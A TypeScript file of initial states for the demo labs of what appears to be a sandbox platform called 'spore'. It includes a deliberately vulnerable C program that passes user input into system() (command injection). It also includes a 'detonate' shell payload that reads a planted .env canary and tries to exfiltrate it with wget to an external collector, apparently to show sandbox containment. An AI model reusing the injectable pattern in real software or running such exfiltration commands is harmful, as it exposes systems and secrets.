import type { CrashStageState, RegretStageState, ToolShedStageState } from "./stages";
import type { DetonateState, FaultDiskState, HeisenbugState, SplitBrainState, ValkeyStageState } from "./stages-unhinged";
import type { CadicalState, LlmFsState, NatsState, RedTeamCState, SwarmFsState, TccRenderState, XrayState } from "./stages-unhinged2";
import type { MultiplayerState, SkinState, TimeTravelState, TuiState } from "./stages-wave3";
import type { PolyglotState } from "./stages-polyglot";
import type { AssayState } from "./stages-assay";
import type { PassportState } from "./stages-passport";
import type { SemguardState } from "./stages-semguard";
import type { GroundingState } from "./stages-grounding";
import type { ThesisState } from "./stages-thesis";
import type { GuiLabState } from "./stages-gui";
import type { SynthLabState } from "./spores/stage-synth";
import type { KpatchLabState } from "./spores/stage-kpatch";
import type { SaveTreeLabState } from "./spores/stage-savetree";
import type { BrowserFsLabState } from "./spores/stage-browserfs";
import type { OscilloscopeLabState } from "./spores/stage-oscilloscope";
import type { CamLabState } from "./spores/stage-cam";
import type { ProofLabState } from "./spores/stage-proof";
import type { TraceToolsState } from "./spores/stage-traces";
import type { V8SidecarState } from "./spores/stage-v8sidecar";
import type { AllowlistFormState } from "./box-drawer";

const REDTEAM_VULN_C = `#include <stdio.h>
#include <stdlib.h>
#include <string.h>

int main(int argc, char **argv) {
  if (argc < 2) return 1;
  char cmd[512];
  snprintf(cmd, sizeof(cmd), "cat /workspace/public/%s", argv[1]);
  return system(cmd);
}
`;
const DEFAULT_ASSAY_CUSTOM_CODE = `function normalizeSlug(input) {
  return String(input || "")
    .toLowerCase()
    .replace(/[^a-z0-9]+/g, "-")
    .replace(/^-+|-+$/g, "");
}
`;
const DEFAULT_SEMGUARD_RULE_UI = `% Only app::config may read environment variables.
ref(From, To, _, File, Line), startsWith(To, "std::env::var"), !within(From, "app::config")
`;
const HTTPS_P = "https://";
const DEFAULT_V8_CODE = `const N = 250000;
const flags = new Uint8Array(N + 1);
let count = 0;
for (let i = 2; i <= N; i++) {
  if (!flags[i]) {
    count++;
    for (let j = i * 2; j <= N; j += i) flags[j] = 1;
  }
}
return { n: N, primes: count };`;

export const INITIAL_REGRET_STATE: RegretStageState = {
  loading: false,
  settling: false,
  error: null,
  wallMs: null,
  branches: [],
  settled: null,
};

export const INITIAL_CRASH_STATE: CrashStageState = {
  url: "https:" + "//docs.mcp.cloudflare.com/mcp",
  loading: false,
  error: null,
  wallMs: null,
  discoveredTools: 0,
  summary: null,
  reportHash: null,
  tools: [],
};

export const INITIAL_TOOLSHED_STATE: ToolShedStageState = {
  name: "word_stats",
  source: [
    "#!/bin/sh",
    "# description: Count lines, words, and bytes with uppercase preview",
    "# inputs: input",
    "# sample: spore turns shell pipes into mcp tools",
    String.raw`printf "%s" "$TOOL_INPUT" | awk '{w+=NF; c+=length($0)} END {printf "words=%d chars=%d\n", w, c}'`,
  ].join("\n"),
  sampleInput: "spore turns shell pipes into mcp tools",
  publishing: false,
  calling: false,
  error: null,
  published: null,
  lastCallResult: null,
};

export const INITIAL_FAULT_STATE: FaultDiskState = {
  mode: "unsafe",
  loading: false,
  error: null,
  wallMs: null,
  journalOps: 0,
  pragma: "",
  summary: null,
  cuts: [],
};

export const INITIAL_VALKEY_STATE: ValkeyStageState = {
  jumpSeconds: 360,
  loading: false,
  error: null,
  wallMs: null,
  snapshot: null,
  keys: [],
};

export const INITIAL_HEISEN_STATE: HeisenbugState = {
  script: [
    'seed=$(cat /workspace/.spore_seed)',
    'echo "running worker with seed=$seed"',
    'rem=$((seed % 7))',
    'if [ "$rem" -eq 3 ]; then',
    '  echo "RACE_DETECTED: lock order inversion on seed=$seed (bucket=$rem)" >&2',
    '  exit 42',
    'fi',
    'echo "OK: ledger checksum balanced (bucket=$rem)"',
  ].join("\n"),
  loading: false,
  error: null,
  wallMs: null,
  replay: false,
  failingSeed: null,
  passedCount: 0,
  failedCount: 0,
  divergence: null,
  runs: [],
};

export const INITIAL_SPLIT_STATE: SplitBrainState = {
  loading: false,
  error: null,
  wallMs: null,
  splitDetected: false,
  conflictSummary: "",
  nodes: [],
};

export const INITIAL_DETONATE_STATE: DetonateState = {
  payload: [
    'echo "1) Reading planted canary secret..."',
    'cat /workspace/.env',
    'echo "2) Attempting exfiltration to external collector..."',
    'wget -qO- -T 2 http:' + '//1.1.1.1/collect 2>&1 || true',
    'echo "3) Checking /mnt/mcp honeypot..."',
    'ls /mnt/mcp/peer/tools | head -n 3',
  ].join("\n"),
  loading: false,
  error: null,
  wallMs: null,
  box: null,
  verdict: null,
  blocked: false,
  canaryTouched: false,
  networkAttempts: 0,
  receiptHash: null,
  pdfReady: false,
  pdfUrl: null,
  typstError: null,
  rego: "",
  stdout: "",
  blockedReasons: [],
};

export const INITIAL_SWARMFS_STATE: SwarmFsState = {
  fileA: "service=billing\nregion=us-east\ntimeout_ms=250\nmax_retries=3\nwal_mode=FULL\n",
  fileB: "service=billing\nregion=eu-west\ntimeout_ms=120\nmax_retries=5\nwal_mode=FULL\n",
  loading: false,
  error: null,
  wallMs: null,
  stdout: "",
};

export const INITIAL_LLMFS_STATE: LlmFsState = {
  prompt: "Summarize why mounting an LLM at /mnt/llm beats SDKs inside a sandbox.",
  loading: false,
  error: null,
  wallMs: null,
  honestReply: "",
  taintedBlocked: null,
  taintedOutput: "",
};

export const INITIAL_TCC_STATE: TccRenderState = {
  source: `#include <stdio.h>

static double myabs(double x) { return x < 0.0 ? -x : x; }
static double mysqrt(double x) {
  if (x <= 0.0) return 0.0;
  double g = x * 0.5 + 0.5;
  for (int i = 0; i < 12; i++) g = 0.5 * (g + x / g);
  return g;
}

int main(void) {
  const int W = 64, H = 40;
  printf("<svg xmlns='http:" "//www.w3.org/2000/svg' viewBox='0 0 %d %d' shape-rendering='crispEdges'>", W, H);
  for (int y = 0; y < H; y++) {
    for (int x = 0; x < W; x++) {
      double u = (x - W * 0.5) / (H * 0.45);
      double v = (H * 0.5 - y) / (H * 0.45);
      double r2 = u * u + v * v;
      int r = 7, g = 15, b = 10;
      if (r2 < 0.85) {
        double z = mysqrt(0.85 - r2);
        double diff = u * 0.55 + v * 0.65 + z * 0.52;
        if (diff < 0.0) diff = 0.0;
        double rim = (1.0 - z) * (1.0 - z);
        r = (int)(12 + diff * 120 + rim * 45);
        g = (int)(45 + diff * 210 + rim * 125);
        b = (int)(26 + diff * 80 + rim * 70);
      } else {
        double ring = myabs(mysqrt(r2) - 1.12);
        if (ring < 0.07) { r = 20; g = 184; b = 120; }
      }
      if (r > 255) r = 255; if (g > 255) g = 255; if (b > 255) b = 255;
      printf("<rect x='%d' y='%d' width='1' height='1' fill='rgb(%d,%d,%d)'/>", x, y, r, g, b);
    }
  }
  printf("</svg>\\n");
  return 0;
}
`,
  loading: false,
  error: null,
  wallMs: null,
  svgBytes: 0,
  svgDataUrl: null,
};

export const INITIAL_CADICAL_STATE: CadicalState = {
  preset: "leaky",
  loading: false,
  error: null,
  wallMs: null,
  verdict: null,
  model: [],
  rawSummary: "",
};

export const INITIAL_NATS_STATE: NatsState = {
  message: "payment.settled:sku=spore-pro",
  loading: false,
  error: null,
  wallMs: null,
  streamMessages: 0,
  replayed: [],
  snapshot: null,
};

export const INITIAL_XRAY_STATE: XrayState = {
  cmd: "sqlite3 /workspace/xray.db 'CREATE TABLE IF NOT EXISTS t(x INT); INSERT INTO t VALUES (42); SELECT count(*) FROM t;'",
  loading: false,
  error: null,
  wallMs: null,
  counts: null,
  topSyscalls: [],
  events: [],
  stdout: "",
};

export const INITIAL_REDTEAMC_STATE: RedTeamCState = {
  source: REDTEAM_VULN_C,
  loading: false,
  error: null,
  wallMs: null,
  hardened: null,
  breachedCount: 0,
  results: [],
};

export const INITIAL_TIMETRAVEL_STATE: TimeTravelState = {
  box: "lab-timetravel",
  loading: false,
  takingOver: false,
  error: null,
  totalMs: null,
  frames: [],
  selectedStep: 2,
  forkedBox: null,
  forkedStep: null,
  forkedMs: null,
  forkedFiles: null,
  ptyEpoch: 0,
};

export const INITIAL_TUI_STATE: TuiState = {
  box: "lab-tui-live",
  seeded: false,
  loading: false,
  hibernated: false,
  error: null,
  generation: null,
  dirtyPages: null,
  compressedBytes: null,
  saveMs: null,
  restoreMs: null,
  screenSnapshot: null,
  ptyEpoch: 1,
  pendingCmd: null,
};

export const INITIAL_MULTIPLAYER_STATE: MultiplayerState = {
  roomBox: "lab-mp-live",
  peers: 2,
  bobForkedBox: null,
  forking: false,
  forkMs: null,
  filesCopied: null,
  error: null,
  bobEpoch: 1,
};

export const INITIAL_SKIN_STATE: SkinState = {
  box: "lab-skin-live",
  loading: false,
  error: null,
  html: "",
  generation: null,
  saveMs: null,
  execMs: null,
  autoRewound: false,
  brickError: null,
  restoredGeneration: null,
  rewindMs: null,
};

export const INITIAL_POLYGLOT_STATE: PolyglotState = {
  loading: false,
  error: null,
  wallMs: null,
  results: [],
  pipe: null,
  fieldNote: [
    {
      tier: "Tier 1 — Core Agent Workhorses",
      langs: "QuickJS (JS), MicroPython, SQLite3, BusyBox sh",
      why: "Highest LLM first-shot accuracy, lowest syscall tax, zero JIT overhead. QuickJS handles JSON/MCP schemas cleanly; MicroPython covers Pythonic data shaping in 578 KB; SQLite3 gives agents deterministic relational storage and query verification.",
    },
    {
      tier: "Tier 2 — Embedded Specialist Power",
      langs: "Lua 5.4 (283 KB), Janet (789 KB), TinyCC (C)",
      why: "Lua is the smallest full scripting VM for sandboxed hooks and config filters. Janet ships a built-in PEG parser that beats fragile regexes for log/protocol extraction. TinyCC compiles and runs real ARM64 C repros in milliseconds.",
    },
    {
      tier: "Tier 3 — Prebuilt Static & Safe Systems Tools",
      langs: "Blood (bgrep/bfd/bdu/bjq/bawk), Static Rust (355 KB), Static Go (1.5 MB)",
      why: "Ship prebuilt ARM64 binaries via R2 lazy mounts instead of running heavy compilers in 64 MiB. Blood delivers zero-unsafe drop-in replacements for rg, fd, du, jq, and awk over a 3-file lazy glibc 2.36 overlay; Rust wins on footprint; Go unlocks existing infra CLIs with GOMAXPROCS=1.",
    },
  ],
};

export const INITIAL_ASSAY_STATE: AssayState = {
  running: false,
  customCode: DEFAULT_ASSAY_CUSTOM_CODE,
  error: null,
  data: null,
};

export const INITIAL_PASSPORT_STATE: PassportState = {
  running: false,
  amount: "25",
  error: null,
  data: null,
};

export const INITIAL_SEMGUARD_STATE: SemguardState = {
  running: false,
  customRule: DEFAULT_SEMGUARD_RULE_UI,
  error: null,
  data: null,
};

export const INITIAL_GROUNDING_STATE: GroundingState = {
  running: false,
  customClaimText: '"port":9090',
  error: null,
  data: null,
};

export const INITIAL_THESIS_STATE: ThesisState = {
  running: false,
  error: null,
  amount: "25",
  viewMode: "human",
  data: null,
};

export const INITIAL_GUI_LAB_STATE: GuiLabState = {
  box: "lab-gui",
  busy: false,
  running: false,
  appId: "hud",
  theme: "spore",
  epoch: 0,
  bootMs: null,
  compileMs: null,
  binaryBytes: null,
  reloads: 0,
  rollbacks: 0,
  connected: false,
  focused: false,
  width: 480,
  height: 320,
  frames: 0,
  fps: 0,
  evSent: 0,
  prompt: "",
  showSource: false,
  source: "",
  messages: [
    {
      id: "m0",
      role: "agent",
      text: "Ready. Boot the pure-DO /dev/fb0 OS or pick a prompt to compile and hot-reload native aarch64 C apps with tcc while keeping the right framebuffer live.",
    },
  ],
  error: null,
};

export const INITIAL_SYNTH_STATE: SynthLabState = {
  preset: "bytebeat",
  expr: "((t * ((t >> 12 | t >> 8) & 63 & t >> 4)) & 255) - 128",
  running: false,
  error: null,
  wallMs: null,
  binaryBytes: 0,
  wavBytes: 0,
  sampleRate: 22_050,
  durationSec: 3,
  peaks: [],
  wavBase64: "",
  source: "",
};

export const INITIAL_KPATCH_STATE: KpatchLabState = {
  running: false,
  error: null,
  result: null,
};

export const INITIAL_SAVETREE_STATE: SaveTreeLabState = {
  running: false,
  error: null,
  wallMs: null,
  root: null,
  branches: [],
};

export const INITIAL_BROWSERFS_STATE: BrowserFsLabState = {
  url: HTTPS_P + "example.com",
  running: false,
  error: null,
  result: null,
};

export const INITIAL_OSCILLOSCOPE_STATE: OscilloscopeLabState = {
  box: "lab-oscilloscope",
  fault: "steady",
  running: false,
  epoch: 0,
  error: null,
  compileMs: null,
  label: "Steady Heartbeat",
};

export const INITIAL_CAM_STATE: CamLabState = {
  filter: "sobel",
  frame: 1,
  running: false,
  error: null,
  wallMs: null,
  ascii: "",
};

export const INITIAL_PROOF_STATE: ProofLabState = {
  preset: "primes",
  running: false,
  verifying: false,
  error: null,
  bundle: null,
  verifyResult: null,
};

export const INITIAL_TRACES_STATE: TraceToolsState = {
  running: false,
  mode: "all",
  error: null,
  wallMs: null,
  sequenceCompiler: null,
  loopBreaker: null,
  skillGradients: null,
  report: null,
};

export const INITIAL_V8SIDECAR_STATE: V8SidecarState = {
  preset: "sieve",
  code: DEFAULT_V8_CODE,
  running: false,
  error: null,
  wallMs: null,
  speedupX: null,
  v8: null,
  qjs: null,
};

export const INITIAL_ALLOWLIST_FORM: AllowlistFormState = {
  url: "",
  methods: ["GET", "POST"],
  headerName: "",
  headerValue: "",
  note: "",
  busy: false,
  error: null,
};
